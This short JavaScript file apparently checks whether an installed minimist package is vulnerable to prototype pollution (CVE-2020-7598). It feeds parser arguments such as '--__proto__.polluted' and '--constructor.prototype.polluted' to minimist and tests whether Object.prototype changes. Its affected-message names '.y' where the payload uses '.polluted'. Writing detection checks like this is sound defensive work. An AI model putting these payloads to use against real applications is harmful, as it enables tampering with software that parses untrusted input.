// Prototype pollution in minimist's argument parser (CVE-2020-7598). The first
// fix closed only the __proto__ route, so this tries each one.
// whichver: package = npm:minimist
// whichver: advisory = GHSA-vh95-rmgr-6w4m

const parse = require('minimist');

for (const path of ['__proto__', 'constructor.prototype', 'x.constructor.prototype', 'x.__proto__']) {
  try {
    parse([`--${path}.polluted`, 'yes']);
  } catch {} // some releases throw instead of assigning
  if ({}.polluted) {
    console.log(`whichver: affected --${path}.y reaches Object.prototype`);
    process.exit();
  }
}
console.log('whichver: unaffected');
